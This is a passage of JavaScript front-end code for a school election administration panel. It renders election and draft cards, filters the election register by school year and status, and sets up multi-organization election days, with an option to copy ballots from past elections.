                    <div class="election-sub">${e.type === 'SSG' ? 'Supreme Student Government' : 'Faculty election — ' + escapeHtml(e.department || '')}</div>
                </div>
            </div>
            ${remainingHtml}
        </div>
        <div class="record-schedule schedule-box">
            <div class="schedule-field schedule-field-date"><span class="schedule-field-label">Election day</span><strong>${fmtDateOnly(e.start_date)}</strong></div>
            <div class="schedule-field schedule-field-status">
                <span class="schedule-field-label">Status</span>
                <strong class="schedule-value status-large ${statusClass(lifecycle)}"><span class="status-dot"></span>${statusLabel(lifecycle)}</strong>
                ${e.has_tie ? '<span class="status-tie">Tie</span>' : ''}
            </div>
            <div class="schedule-field schedule-field-year"><span class="schedule-field-label">School year</span><strong class="schedule-value schedule-year-value">${escapeHtml(e.target_school_year_label || '—')}</strong></div>
        </div>
        <div class="record-actions card-actions">
            <div class="action-group-primary">${primaryActions}</div>
            <div class="action-group-secondary">${secondaryActions}</div>
        </div>
    </article>`;
}

function renderElectionDayDraftCard(draft){
    const state = draft.state || {};
    const selectedKeys = Array.isArray(state.selectedOrganizations) ? state.selectedOrganizations : [];
    const organizations = new Map(setupOrganizations().map(organization => [organization.key, organization]));
    const included = selectedKeys.map(key => organizations.get(key)?.label || (String(key).startsWith('DSG:') ? `${String(key).slice(4)} (DSG)` : String(key)));
    const ready = selectedKeys.filter(key => electionBallotIsReady(state.elections?.[key])).length;
    const dateLabel = state.startDate ? fmtDateOnly(state.startDate) : 'Date not set';
    return `
        <article class="election-card election-record election-day-draft-card status-draft">
            <div class="record-main">
                <div class="record-identity"><div><span class="status-pill status-draft">Draft</span><h2 class="election-title">${escapeHtml(draft.title || 'Untitled election day')}</h2><div class="election-sub">${escapeHtml(draft.target_school_year_label || 'School year not set')}</div></div></div>
            </div>
            <div class="record-schedule schedule-box">
                <div class="schedule-field schedule-field-date"><span class="schedule-field-label">Planned date</span><strong>${escapeHtml(dateLabel)}</strong></div>
                <div class="schedule-field schedule-field-status"><span class="schedule-field-label">School year</span><strong class="schedule-value schedule-year-value">${escapeHtml(draft.target_school_year_label || '—')}</strong></div>
                <div class="schedule-field schedule-field-year"><span class="schedule-field-label">Readiness</span><strong class="schedule-value schedule-year-value">${ready} of ${selectedKeys.length} selected ready</strong></div>
            </div>
            <div class="draft-card-organizations"><span class="schedule-field-label">Included organizations</span><div class="draft-organization-list">${included.length ? included.map(label => `<span class="sy-badge">${escapeHtml(label)}</span>`).join('') : '<span class="election-sub">No organizations selected</span>'}</div></div>
            <div class="record-actions card-actions"><div class="action-group-primary"><button class="btn btn-primary btn-sm" onclick="openElectionDayDraft(${Number(draft.id)})">Continue setup</button></div><div class="action-group-secondary"><button class="btn btn-danger btn-sm" onclick="deleteElectionDayDraft(${Number(draft.id)})">Delete</button></div></div>
        </article>`;
}

function electionSchoolYearOptions(){
    const counts = {};
    currentElections.forEach(e => {
        const key = e.target_school_year_id || 'none';
        counts[key] = (counts[key] || 0) + 1;
    });
    electionDayDrafts.forEach(draft => {
        const key = draft.target_school_year_id || 'none';
        counts[key] = (counts[key] || 0) + 1;
    });
    const years = schoolYearOptions.length ? schoolYearOptions : (activeSchoolYear ? [activeSchoolYear] : []);
    return `<option value="all">All school years</option>` + years.map(sy =>
        `<option value="${sy.id}" ${String(electionSchoolYearFilter) === String(sy.id) ? 'selected' : ''}>${escapeHtml(sy.label)} · ${counts[sy.id] || 0}</option>`
    ).join('');
}

function renderElectionList(){
    const container = document.getElementById('panel-election');
    const years = schoolYearOptions.length ? schoolYearOptions : (activeSchoolYear ? [activeSchoolYear] : []);
    const validYear = electionSchoolYearFilter === 'all' || years.some(sy => String(sy.id) === String(electionSchoolYearFilter));
    if (!validYear) electionSchoolYearFilter = 'all';

    const syFilteredElections = electionSchoolYearFilter === 'all'
        ? currentElections
        : currentElections.filter(e => String(e.target_school_year_id) === String(electionSchoolYearFilter));
    const syFilteredDrafts = electionSchoolYearFilter === 'all'
        ? electionDayDrafts
        : electionDayDrafts.filter(draft => String(draft.target_school_year_id) === String(electionSchoolYearFilter));
    const statusCounts = {};
    syFilteredElections.forEach(e => {
        const group = electionStatusGroup(e.status);
        statusCounts[group] = (statusCounts[group] || 0) + 1;
    });
    if (syFilteredDrafts.length) statusCounts.draft = (statusCounts.draft || 0) + syFilteredDrafts.length;
    if (electionStatusFilter !== 'all' && !statusCounts[electionStatusFilter]) electionStatusFilter = 'all';
    const filteredElections = electionStatusFilter === 'all'
        ? syFilteredElections
        : syFilteredElections.filter(e => electionStatusGroup(e.status) === electionStatusFilter);
    const filteredDrafts = electionStatusFilter === 'all' || electionStatusFilter === 'draft' ? syFilteredDrafts : [];
    const visibleCount = filteredElections.length + filteredDrafts.length;

    const registerHeader = `
        <div class="register-heading">
            <div><h2>Election register</h2><p>Review every school year, follow the four lifecycle stages, and start a shared election day for one or more organizations.</p></div>
            <div class="register-actions"><button class="btn btn-primary" onclick="openCreateElection()">New election</button></div>
        </div>`;
    const schoolYearFilter = years.length ? `
        <div class="register-tools">
            <div class="register-tools-summary"><span class="eyebrow">Filter the register</span><span>${visibleCount} of ${currentElections.length + electionDayDrafts.length} records in view</span></div>
            <label class="field-inline" for="electionSchoolYearFilter"><span>School year</span><select id="electionSchoolYearFilter" onchange="electionSchoolYearFilter=this.value; renderElectionList();">${electionSchoolYearOptions()}</select></label>
        </div>` : '';
    const filterPills = ['all', ...ELECTION_STATUS_ORDER.filter(s => statusCounts[s])].map(s => {
        const isAll = s === 'all';
        const selected = electionStatusFilter === s;
        const label = isAll ? 'All records' : ELECTION_STATUS_GROUP_LABEL[s];
        const count = isAll ? syFilteredElections.length + syFilteredDrafts.length : statusCounts[s];
        return `<button type="button" class="register-filter ${selected ? 'selected' : ''}" aria-pressed="${selected}" onclick="electionStatusFilter='${s}'; renderElectionList();">${isAll ? '' : `<span class="dot" style="background:${ELECTION_STATUS_DOT_COLOR[s]};"></span>`}${label}<span class="fbadge">${count}</span></button>`;
    }).join('');

    let groupsHtml = '';
    ELECTION_STATUS_ORDER.forEach((status, groupIndex) => {
        const group = filteredElections.filter(e => electionStatusGroup(e.status) === status);
        const groupedDrafts = status === 'draft' ? filteredDrafts : [];
        const groupCount = group.length + groupedDrafts.length;
        if (!groupCount) return;
        groupsHtml += `
            <section class="register-group" aria-labelledby="register-status-${status}">
                <header class="register-group-heading"><div class="register-group-title"><span class="register-group-number">0${groupIndex + 1}</span><h3 id="register-status-${status}">${ELECTION_STATUS_GROUP_LABEL[status]}</h3></div><span>${groupCount} ${groupCount === 1 ? 'election' : 'elections'}</span></header>
                <div class="election-cards">${groupedDrafts.map(renderElectionDayDraftCard).join('')}${group.map(renderElectionCard).join('')}</div>
            </section>`;
    });

    const emptyHtml = visibleCount ? '' : `
        <div class="empty-state"><span class="empty-code">00</span><h3>No elections in this view</h3><p>Choose another school year or use New election to start an election day.</p></div>`;
    container.innerHTML = `
        <div id="electionListView">
            ${registerHeader}
            ${schoolYearFilter}
            <div class="register-filter-wrap"><span class="register-filter-label">Status</span><div class="register-filters">${filterPills}</div></div>
            ${groupsHtml}
            ${emptyHtml}
        </div>
        <div id="electionSetupView" style="display:none;"></div>
        <div id="electionWizardView" style="display:none;"></div>`;
}

// Lightweight election updates are limited to results visibility.
async function electionPatch(id, extra){
    try {
        const res = await fetch(ELECTIONS_API, {
            method: 'PUT',
            headers: {'Content-Type': 'application/json'},
            body: JSON.stringify({csrf_token: CSRF_TOKEN, id, ...extra})
        });
        const data = await res.json();
        if (!res.ok || data.error) { showToast(data.error || 'Action failed.', 'error'); return false; }
        return true;
    } catch (e) { showToast('Network error. Please try again.', 'error'); return false; }
}

async function setElectionVisibility(id, visibility){
    const e = currentElections.find(e => String(e.id) === String(id));
    const ok = await electionPatch(id, {results_visibility: visibility});
    if (!ok) return;
    addLog(`Set results visibility for "${e ? e.name : id}" to "${visibility}"`);
    showToast('Results visibility updated.', 'success');
    await loadElectionList();
    if (document.getElementById('panel-results').classList.contains('active')) renderResults();
}

async function deleteElection(id){
    const e = currentElections.find(e => String(e.id) === String(id));
    const confirmed = await showConfirmModal({
        title: 'Delete this election?',
        message: `Deleting "${e ? e.name : 'this election'}" permanently removes its positions, candidates, and any votes already cast. This cannot be undone.`,
        confirmLabel: 'Delete Election',
    });
    if (!confirmed) return;
    try {
        const res = await fetch(ELECTIONS_API, {
            method: 'DELETE',
            headers: {'Content-Type': 'application/json'},
            body: JSON.stringify({csrf_token: CSRF_TOKEN, id, confirm_delete: true})
        });
        const data = await res.json();
        if (!res.ok || data.error) { showToast(data.error || 'Delete failed.', 'error'); return; }
    } catch (err) { showToast('Network error. Please try again.', 'error'); return; }
    addLog(`Deleted election: ${e ? e.name : id}`);
    showToast('Election deleted.', 'success');
    await loadElectionList();
}

async function deleteElectionDayDraft(id){
    const draft = electionDayDrafts.find(item => String(item.id) === String(id));
    const confirmed = await showConfirmModal({
        title: 'Delete this election day draft?',
        message: `Delete "${draft ? draft.title : 'this draft'}" and its saved ballot setup? This cannot be undone.`,
        confirmLabel: 'Delete draft',
        danger: true
    });
    if (!confirmed) return;
    try {
        const response = await fetch(ELECTIONS_API, {
            method: 'DELETE',
            headers: {'Content-Type': 'application/json'},
            body: JSON.stringify({csrf_token: CSRF_TOKEN, draft_id: Number(id), confirm_delete: true})
        });
        const result = await response.json();
        if (!response.ok || result.error) {
            showToast(result.error || 'Delete failed.', 'error');
            return;
        }
    } catch (e) {
        showToast('Network error. Please try again.', 'error');
        return;
    }
    electionDayDrafts = electionDayDrafts.filter(item => String(item.id) !== String(id));
    renderElectionList();
    showToast('Election day draft deleted.', 'success');
}

function viewElectionResults(id){
    showPanel('results', id);
}

function setupOrganizations(){
    const organizations = [{key: 'SSG', type: 'SSG', department: '', label: 'SSG', description: 'Supreme Student Government · school-wide'}];
    (settingsData.departments || []).forEach(department => {
        const code = department.code;
        organizations.push({
            key: organizationKey('DSG', code),
            type: 'DSG',
            department: code,
            label: `${code} (DSG)`,
            description: `${department.name || code} · faculty election`
        });
    });
    return organizations;
}

function organizationKey(type, department){
    return type === 'SSG' ? 'SSG' : `DSG:${department || ''}`;
}

function organizationHasStartedElection(key){
    return currentElections.some(e => {
        const status = electionStatusGroup(e.status);
        return organizationKey(e.type, e.department) === key && (status === 'scheduled' || status === 'ongoing' || e.status === 'paused');
    });
}

function electionCloneSources(){
    const terminalElections = (currentElections || []).filter(election => ['closed', 'ended', 'archived'].includes(election.status));
    const targetYearId = String(electionSetupDraft?.targetSchoolYearId ?? '');
    if (electionCloneMode === 'election') {
        return terminalElections
            .filter(election => String(election.target_school_year_id) !== targetYearId)
            .slice()
            .sort((a, b) => String(b.start_date || '').localeCompare(String(a.start_date || '')) || Number(b.id) - Number(a.id))
            .map(election => ({
                value: String(election.id),
                group: `${election.target_school_year_label || 'No school year'} · ${fmtDateOnly(election.start_date)}`,
                label: `${election.name} · ${election.type === 'SSG' ? 'SSG' : `${election.department || ''} (DSG)`}`
            }));
    }
    return (schoolYearOptions || [])
        .filter(year => String(year.id) !== targetYearId && terminalElections.some(election => String(election.target_school_year_id) === String(year.id)))
        .sort((a, b) => Number(b.start_year) - Number(a.start_year) || Number(b.sort_order) - Number(a.sort_order))
        .map(year => ({ value: String(year.id), group: 'Past school years', label: year.label }));
}

function electionBallotIsReady(ballot){
    return !!ballot
        && Array.isArray(ballot.positions)
        && ballot.positions.length > 0
        && ballot.positions.every(position =>
            typeof position.title === 'string' && position.title.trim()
            && Array.isArray(position.candidates)
            && position.candidates.length > 0
            && position.candidates.every(candidate => typeof candidate.name === 'string' && candidate.name.trim())
        );
}

function electionDayIsReady(){
    const selected = new Set(electionSetupDraft?.selectedOrganizations || []);
    const organizations = setupOrganizations().filter(organization => selected.has(organization.key));
    return organizations.length > 0 && organizations.every(organization => electionBallotIsReady(electionSetupDraft?.elections?.[organization.key]));
}

function toggleSetupOrganization(key, selected){
    if (!electionSetupDraft) return;
    const organization = setupOrganizations().find(item => item.key === key);
    if (!organization) return;
    if (selected && organizationHasStartedElection(key) && !electionSetupDraft.elections[key]?.id) {
        showToast('This organization already has an upcoming or ongoing election.', 'warning');
        return;
    }
    const selection = new Set(electionSetupDraft.selectedOrganizations || []);
    if (selected) selection.add(key); else selection.delete(key);
    electionSetupDraft.selectedOrganizations = setupOrganizations()
        .map(item => item.key)
        .filter(item => selection.has(item));
    renderElectionSetup();
}

function toggleAllOrganizations(selected){
    if (!electionSetupDraft) return;
    electionSetupDraft.selectedOrganizations = selected
        ? setupOrganizations().map(organization => organization.key)
        : [];
    renderElectionSetup();
}

function schoolYearForSetup(){
    return schoolYearOptions.find(sy => String(sy.id) === String(electionSetupDraft?.targetSchoolYearId))
        || activeSchoolYear
        || schoolYearOptions[0]
        || null;
}

function refreshElectionSetupSchoolYearLabels(){
    if (!electionSetupDraft) return;
    const label = schoolYearForSetup()?.label || '';
    Object.values(electionSetupDraft.elections).forEach(ballot => { ballot.targetSchoolYearLabel = label; });
}

function changeElectionSetupSchoolYear(yearId){
    electionSetupDraft.targetSchoolYearId = yearId;
    refreshElectionSetupSchoolYearLabels();
    renderElectionSetup();
}

function blankElectionBallot(type = '', department = ''){
    const setupYear = schoolYearForSetup();
    return {
        id: null,
        type,
        department,
        name: '',
        status: 'draft',
        resultsVisibility: 'after',
        targetSchoolYearLabel: setupYear ? setupYear.label : '',
        partiesEnabled: false,
        parties: [],
        positions: [{
            title: '',
            candidates: [{name:'', photo:'', candidate_year:'', department: type === 'DSG' ? department : '', platform:'', party:''}],
            winner_count: 1,
            candidate_limit: null,
            year_restriction: ''
        }]
    };
}

function clonedElectionPositions(positions, department, includeCandidates){
    return (Array.isArray(positions) ? positions : []).map(position => {
        const winnerCount = Math.max(1, parseInt(position.winner_count, 10) || 1);
        const candidates = includeCandidates
            ? (Array.isArray(position.candidates) ? position.candidates : []).map(candidate => ({
                name: String(candidate.name || ''),
                photo: String(candidate.photo || ''),
                candidate_year: String(candidate.candidate_year || ''),
                department: String(candidate.department || department || ''),
                platform: String(candidate.platform || ''),
                party: String(candidate.party || '')
            }))
            : Array.from({ length: winnerCount }, () => ({
                name: '',
                photo: '',
                candidate_year: '',
                department: department || '',
                platform: '',
                party: ''
            }));
        return {
            title: String(position.title || ''),
            winner_count: winnerCount,
            candidate_limit: position.candidate_limit ? parseInt(position.candidate_limit, 10) || null : null,
            year_restriction: position.year_restriction || '',
            candidates
        };
    });
}

function blankDraft(){
    return blankElectionBallot();
}

function electionPayloadFromDetail(data){
    return {
        id: data.id || null,
        type: data.type,
        department: data.department || '',
        name: data.name || '',
        status: data.status || 'draft',
        resultsVisibility: data.results_visibility || 'after',
        targetSchoolYearLabel: data.target_school_year_label || '',
        partiesEnabled: !!data.parties_enabled,
        parties: Array.isArray(data.parties) ? data.parties : [],
        positions: (data.positions || []).map(position => ({
            title: position.title,
            winner_count: position.winner_count || 1,
            candidate_limit: position.candidate_limit || null,
            year_restriction: position.year_restriction || '',
            candidates: (position.candidates || []).map(candidate => ({
                name: candidate.name || '',
                photo: candidate.photo || '',
                candidate_year: candidate.candidate_year || '',
                department: candidate.department || '',
                platform: candidate.platform || '',
                party: candidate.party || ''
            }))
        }))
    };
}

function changeElectionSetupTime(field, value){
    if (!electionSetupDraft || !['startTime', 'endTime'].includes(field)) return;
    electionSetupDraft[field] = String(value || '');
    renderElectionSetup();
}

function stageElectionSetupWizard(){
    if (!electionSetupDraft || wizardMode !== 'setup' || !setupEditingKey || !wizardDraft) return;
    if (JSON.stringify(wizardDraft) === wizardOriginalSnapshot) return;
    const ballot = JSON.parse(JSON.stringify(wizardDraft));
    const selectedYear = schoolYearForSetup();
    if (selectedYear) ballot.targetSchoolYearLabel = selectedYear.label;
    electionSetupDraft.elections[setupEditingKey] = ballot;
}

async function saveElectionDayDraft({quiet = false} = {}){
    if (!electionSetupDraft || electionDaySaving) return false;
    if (electionCloneApplying) {
        showToast('Wait for copying to finish before saving.', 'warning');
        return false;
    }
    stageElectionSetupWizard();
    const setupDraft = electionSetupDraft;
    const title = String(setupDraft.title || '').trim();
    if (!title) {
        showToast('Enter an election day title before saving.', 'warning');
        return false;
    }
    const savedSetup = JSON.parse(JSON.stringify(setupDraft));
    savedSetup.title = title;
    const savedId = setupDraft.id || null;
    electionDaySaving = true;
    renderElectionSetup();
    try {
        const response = await fetch(ELECTIONS_API, {
            method: 'POST',
            headers: {'Content-Type': 'application/json'},
            body: JSON.stringify({
                csrf_token: CSRF_TOKEN,
                action: 'save',
                id: savedId,
                title,
                startDate: electionSetupDraft.startDate,
                startTime: electionSetupDraft.startTime,
                endTime: electionSetupDraft.endTime,
                targetSchoolYearId: electionSetupDraft.targetSchoolYearId,
                selectedOrganizations: electionSetupDraft.selectedOrganizations,
                elections: electionSetupDraft.elections
            })
        });
        const result = await response.json();
        if (!response.ok || !result.success || !result.draft) {
            showToast(result.error || 'Could not save this draft.', 'error');
            return false;
        }
        const draftId = Number(result.draft.id);
        if (electionSetupDraft === setupDraft) {
            electionSetupDraft.id = draftId;
            electionSetupOriginalSnapshot = JSON.stringify({...savedSetup, id: draftId});
        }
        electionDayDrafts = [result.draft, ...electionDayDrafts.filter(draft => String(draft.id) !== String(draftId))];
        if (!quiet) showToast('Election day saved as a draft.', 'success');
        return true;
    } catch (e) {
        showToast('Network error. The draft could not be saved.', 'error');
        return false;
    } finally {
        electionDaySaving = false;
        if (electionSetupDraft) renderElectionSetup();
    }
}

function openCreateElection(){
    electionSetupRequestId++;
    const targetYear = activeSchoolYear || schoolYearOptions[0] || null;
    const localToday = todayDateValue();
    electionSetupDraft = {
        id: null,
        title: targetYear ? `${targetYear.label} Election Day` : 'Election Day',
        startDate: localToday,
        startTime: '08:00',
        endTime: '17:00',
        targetSchoolYearId: targetYear ? targetYear.id : '',
        selectedOrganizations: setupOrganizations().map(organization => organization.key),
        elections: {}
    };
    electionSetupOriginalSnapshot = JSON.stringify(electionSetupDraft);
    wizardDraft = null;
    wizardOriginalSnapshot = null;
    setupEditingKey = null;
    electionCloneOpen = false;
    electionCloneMode = 'school-year';
    electionCloneSourceId = '';
    electionCloneOptions = {name: false, positions: true, candidates: false};
    electionCloneApplying = false;
    electionCloneApplyingDraft = null;
    const listView = document.getElementById('electionListView');
    const setupView = document.getElementById('electionSetupView');
    const wizardView = document.getElementById('electionWizardView');
    if (listView) listView.style.display = 'none';
    if (wizardView) wizardView.style.display = 'none';
    if (setupView) {
        setupView.style.display = 'block';
        renderElectionSetup();
    }
}

function openElectionClonePicker(){
    electionCloneOpen = true;
    electionCloneMode = 'school-year';
    electionCloneOptions = {name: false, positions: true, candidates: false};
    const sources = electionCloneSources();
    electionCloneSourceId = String(sources[0]?.value || '');
    renderElectionSetup();
}

function changeElectionCloneMode(mode){
    electionCloneMode = mode === 'election' ? 'election' : 'school-year';
    const sources = electionCloneSources();
    electionCloneSourceId = String(sources[0]?.value || '');
    renderElectionSetup();
}

function changeElectionCloneSource(value){
    electionCloneSourceId = String(value || '');
}

function toggleElectionCloneOption(option, checked){
    if (!['name', 'positions', 'candidates'].includes(option)) return;
    electionCloneOptions[option] = !!checked;
    if (option === 'candidates' && checked) electionCloneOptions.positions = true;
    if (option === 'positions' && !checked && electionCloneOptions.candidates) electionCloneOptions.positions = true;
}

function closeElectionClonePicker(){
    if (electionCloneApplying) return;
    electionCloneOpen = false;
    electionCloneSourceId = '';
    renderElectionSetup();
}

function electionClonePickerHTML(){
    if (!electionCloneOpen) return '';
    const sources = electionCloneSources();
    const selectedSourceId = sources.some(source => String(source.value) === String(electionCloneSourceId))
        ? String(electionCloneSourceId)
        : String(sources[0]?.value || '');
    const sourceLabel = electionCloneMode === 'election' ? 'Past election day' : 'Past school year';
    const groups = new Map();
    sources.forEach(source => {
        if (!groups.has(source.group)) groups.set(source.group, []);
        groups.get(source.group).push(source);
    });
    const sourceOptions = [...groups.entries()].map(([group, items]) => `<optgroup label="${escapeHtml(group)}">${items.map(source => `<option value="${escapeHtml(source.value)}" ${String(source.value) === selectedSourceId ? 'selected' : ''}>${escapeHtml(source.label)}</option>`).join('')}</optgroup>`).join('');
    return `
        <div class="modal-overlay election-clone-overlay">
            <div class="modal-box election-clone-modal" role="dialog" aria-modal="true" aria-labelledby="electionCloneHeading" aria-describedby="electionCloneDescription">
                <div class="election-clone-heading"><div><h3 id="electionCloneHeading">Copy from past election</h3><p id="electionCloneDescription">Fill checked organizations from matching ended elections. Unmatched and unchecked organizations stay unchanged.</p></div><button type="button" class="btn btn-secondary btn-sm" onclick="closeElectionClonePicker()" ${electionCloneApplying ? 'disabled' : ''}>Close</button></div>
                <div class="election-clone-modes" role="group" aria-label="Past election source">
                    <button type="button" class="template-mode ${electionCloneMode === 'school-year' ? 'selected' : ''}" aria-pressed="${electionCloneMode === 'school-year'}" onclick="changeElectionCloneMode('school-year')" ${electionCloneApplying ? 'disabled' : ''}>Past school year</button>
                    <button type="button" class="template-mode ${electionCloneMode === 'election' ? 'selected' : ''}" aria-pressed="${electionCloneMode === 'election'}" onclick="changeElectionCloneMode('election')" ${electionCloneApplying ? 'disabled' : ''}>Past election day</button>
                </div>
                <div class="election-clone-options" role="group" aria-label="Details to copy">
                    <label><input type="checkbox" ${electionCloneOptions.name ? 'checked' : ''} ${electionCloneApplying ? 'disabled' : ''} onchange="toggleElectionCloneOption('name', this.checked)"><span><strong>Election name</strong><small>Add (Copy) to each source title.</small></span></label>
                    <label><input id="clonePositions" type="checkbox" ${electionCloneOptions.positions ? 'checked' : ''} ${electionCloneOptions.candidates || electionCloneApplying ? 'disabled' : ''} onchange="toggleElectionCloneOption('positions', this.checked)"><span><strong>Positions</strong><small>Copy every position and seat.</small></span></label>
                    <label><input type="checkbox" ${electionCloneOptions.candidates ? 'checked' : ''} ${electionCloneApplying ? 'disabled' : ''} onchange="toggleElectionCloneOption('candidates', this.checked);renderElectionSetup()"><span><strong>Candidates</strong><small>Includes and locks Positions.</small></span></label>
                </div>
                <div class="election-clone-fields">
                    <label class="form-field" for="electionCloneSource"><span>${sourceLabel}</span><select id="electionCloneSource" onchange="changeElectionCloneSource(this.value)" ${electionCloneApplying ? 'disabled' : ''}>${sources.length ? sourceOptions : '<option value="">No past elections available</option>'}</select></label>
                    <div class="election-clone-actions"><button type="button" class="btn btn-secondary" onclick="closeElectionClonePicker()" ${electionCloneApplying ? 'disabled' : ''}>Cancel</button><button type="button" class="btn btn-primary" onclick="applyElectionClone()" ${!sources.length || electionCloneApplying || (!electionCloneOptions.name && !electionCloneOptions.positions && !electionCloneOptions.candidates) ? 'disabled' : ''}>${electionCloneApplying ? '<span class="btn-spinner" aria-hidden="true"></span>Copying…' : 'Copy to selected'}</button></div>
                </div>
            </div>
        </div>`;
}

async function applyElectionClone(){
    if (!electionSetupDraft || electionCloneApplying) return;
    if (!electionCloneOptions.name && !electionCloneOptions.positions && !electionCloneOptions.candidates) {
        showToast('Choose at least one detail to copy.', 'warning');
        return;
    }
    const sources = electionCloneSources();
    const source = sources.find(item => String(item.value) === String(electionCloneSourceId));
    if (!source) { showToast('Choose a past election or school year.', 'warning'); return; }

    const setupDraft = electionSetupDraft;
    const targetYearId = setupDraft.targetSchoolYearId;
    const selected = new Set(setupDraft.selectedOrganizations || []);
    const organizations = setupOrganizations().filter(organization => selected.has(organization.key));
    const terminalElections = (currentElections || []).filter(election => ['closed', 'ended', 'archived'].includes(election.status));
    let matches = [];

    if (electionCloneMode === 'election') {
        const election = terminalElections.find(item => String(item.id) === String(source.value));
        const organization = election && organizations.find(item => organizationKey(election.type, election.department) === item.key);
        if (organization && (!organizationHasStartedElection(organization.key) || setupDraft.elections[organization.key]?.id)) {
            matches = [{ organization, election }];
        }
    } else {
        const latestByOrganization = new Map();
        terminalElections
            .filter(election => String(election.target_school_year_id) === String(source.value))
            .forEach(election => {
                const key = organizationKey(election.type, election.department);
                const previous = latestByOrganization.get(key);
                if (!previous
                    || String(election.start_date || '') > String(previous.start_date || '')
                    || (String(election.start_date || '') === String(previous.start_date || '') && Number(election.id) > Number(previous.id))) {
                    latestByOrganization.set(key, election);
                }
            });
        matches = organizations
            .map(organization => {
                const election = latestByOrganization.get(organization.key);
                if (!election || (organizationHasStartedElection(organization.key) && !setupDraft.elections[organization.key]?.id)) return null;
                return { organization, election };
            })
            .filter(Boolean);
    }

    if (!matches.length) { showToast('No matching checked organizations are available to copy.', 'warning'); return; }
    const replacing = matches.filter(match => setupDraft.elections[match.organization.key]).length;
    if (replacing && !(await showConfirmModal({
        title: 'Overwrite existing ballots?',
        message: `${replacing} checked ${replacing === 1 ? 'organization has' : 'organizations have'} draft data. Applying this copy will overwrite the selected details. Ballot settings are kept.`,
        confirmLabel: 'Copy and overwrite',
        danger: true
    }))) return;
    if (electionSetupDraft !== setupDraft || setupDraft.targetSchoolYearId !== targetYearId) return;

    const selectedYear = schoolYearForSetup();
    electionCloneApplyingDraft = setupDraft;
    electionCloneApplying = true;
    renderElectionSetup();
    try {
        const details = await Promise.all(matches.map(async ({ election }) => {
            const cacheKey = String(election.id);
            const cached = electionDetailsCache[cacheKey];
            if (cached && Array.isArray(cached.positions)) return cached;
            const response = await fetch(`${ELECTIONS_API}?id=${encodeURIComponent(election.id)}`);
            const data = await response.json();
            if (!response.ok || data.error) throw new Error(data.error || 'Could not load the past election.');
            electionDetailsCache[cacheKey] = data;
            return data;
        }));
        if (electionSetupDraft !== setupDraft || setupDraft.targetSchoolYearId !== targetYearId) return;

        const updates = matches.map((match, index) => {
            const detail = details[index];
            if (electionCloneOptions.positions && (!Array.isArray(detail.positions) || !detail.positions.length)) return null;
            const existing = setupDraft.elections[match.organization.key];
            const ballot = existing ? JSON.parse(JSON.stringify(existing)) : blankElectionBallot(match.organization.type, match.organization.department);
            if (electionCloneOptions.positions) {
                ballot.positions = clonedElectionPositions(detail.positions, match.organization.department, electionCloneOptions.candidates);
            }
            if (electionCloneOptions.name) ballot.name = `${String(match.election.name || 'Election').slice(0, 93)} (Copy)`;
            ballot.targetSchoolYearLabel = selectedYear?.label || ballot.targetSchoolYearLabel || '';
            if (!existing) ballot.name = electionCloneOptions.name ? ballot.name : `${match.organization.label} Election${selectedYear?.label ? ` ${selectedYear.label}` : ''}`;
            return { key: match.organization.key, ballot };
        }).filter(Boolean);

        if (!updates.length) { showToast('The selected source has no matching details to copy.', 'warning'); return; }
        updates.forEach(update => { setupDraft.elections[update.key] = update.ballot; });
        electionCloneOpen = false;
        electionCloneSourceId = '';
        showToast(`Copied details for ${updates.length} ${updates.length === 1 ? 'organization' : 'organizations'}.`, 'success');
    } catch (error) {
        if (electionSetupDraft === setupDraft && setupDraft.targetSchoolYearId === targetYearId) {
            showToast(error.message || 'Could not copy the past election. Please try again.', 'error');
        }
    } finally {
        if (electionCloneApplyingDraft === setupDraft) {
            electionCloneApplying = false;
            electionCloneApplyingDraft = null;
        }
        if (electionSetupDraft === setupDraft) renderElectionSetup();
    }
}

function renderElectionSetup(){
    const container = document.getElementById('electionSetupView');
    if (!container || !electionSetupDraft) return;
    const selectedYear = schoolYearForSetup();
    const organizations = setupOrganizations();
    const selectedKeys = new Set(electionSetupDraft.selectedOrganizations || []);
    const selectedOrganizations = organizations.filter(organization => selectedKeys.has(organization.key));
    const readyOrganizations = selectedOrganizations.filter(organization => electionBallotIsReady(electionSetupDraft.elections[organization.key]));
    const allConfigured = electionDayIsReady();
    const remaining = selectedOrganizations.length - readyOrganizations.length;
    const cloneSources = electionCloneSources();
    if (electionCloneOpen && !cloneSources.some(source => String(source.value) === String(electionCloneSourceId))) {
        electionCloneSourceId = String(cloneSources[0]?.value || '');
    }
    const years = schoolYearOptions.length ? schoolYearOptions : (selectedYear ? [selectedYear] : []);
    const organizationCards = organizations.map((organization, index) => {
        const ballot = electionSetupDraft.elections[organization.key];
        const selected = selectedKeys.has(organization.key);
        const blocked = organizationHasStartedElection(organization.key) && !ballot?.id;
        const positionCount = ballot ? ballot.positions.length : 0;
        const candidateCount = ballot ? ballot.positions.reduce((sum, position) => sum + position.candidates.length, 0) : 0;
        const ballotReady = electionBallotIsReady(ballot);
        const state = !selected ? 'Not selected' : blocked ? 'Unavailable' : ballot ? (ballotReady ? 'Ready' : 'Needs candidates') : 'Not configured';
        const action = `<button class="btn ${ballot ? 'btn-secondary' : 'btn-primary'} btn-sm" data-setup-organization="${escapeHtml(organization.key)}" onclick="openSetupOrganization(this.dataset.setupOrganization)" ${!selected || blocked ? 'disabled' : ''}>${ballot ? 'Edit ballot' : 'Set up election'}</button>`;
        return `
            <article class="setup-organization ${selected ? 'selected' : 'unselected'} ${ballot ? 'configured' : ''} ${blocked ? 'blocked' : ''}">
                <input class="setup-organization-select" type="checkbox" id="setupOrganization${index}" data-setup-organization="${escapeHtml(organization.key)}" aria-label="Include ${escapeHtml(organization.label)}" ${selected ? 'checked' : ''} ${blocked && !ballot?.id ? 'disabled' : ''} onchange="toggleSetupOrganization(this.dataset.setupOrganization, this.checked)">
                <div class="election-logo-badge setup-organization-logo">${electionLogoHtml(organization.type, organization.department)}</div>
                <div class="setup-organization-copy">
                    <span class="eyebrow">${organization.type === 'SSG' ? 'School-wide' : 'Faculty government'}</span>
                    <h3>${escapeHtml(organization.label)}</h3>
                    <p>${escapeHtml(organization.description)}</p>
                    ${ballot ? `<div class="setup-ballot-summary"><span>${escapeHtml(ballot.name || 'Untitled election')}</span><small>${positionCount} ${positionCount === 1 ? 'position' : 'positions'} · ${candidateCount} ${candidateCount === 1 ? 'candidate' : 'candidates'}</small></div>` : ''}
                </div>
                <div class="setup-organization-action"><span class="setup-state ${ballotReady ? 'ready' : ''}">${state}</span>${action}</div>
            </article>`;
    }).join('');

    container.innerHTML = `
        <div class="election-setup">
            <div class="setup-heading">
